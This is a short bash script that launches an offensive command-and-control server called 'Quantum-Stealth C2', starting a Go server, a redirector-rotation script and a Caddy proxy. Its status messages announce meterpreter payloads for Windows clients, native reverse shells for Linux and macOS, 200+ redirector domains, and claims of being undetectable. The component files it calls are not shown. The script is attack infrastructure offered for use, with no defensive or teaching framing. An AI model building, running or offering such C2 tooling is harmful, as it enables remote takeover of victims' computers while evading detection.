#!/bin/bash
echo "[+] Starting Quantum-Stealth C2 – 200+ real redirectors – full shellcode payloads"
go run server.go &
./rotator.sh &
caddy run --config Caddyfile &
echo "[+] C2 active on https://(any domain from redirectors.txt)"
echo "[+] Windows clients → User-Agent: Windows → get meterpreter"
echo "[+] Linux/macOS → get native reverse shells"
echo "[+] Unkillable. Undetectable. Eternal."
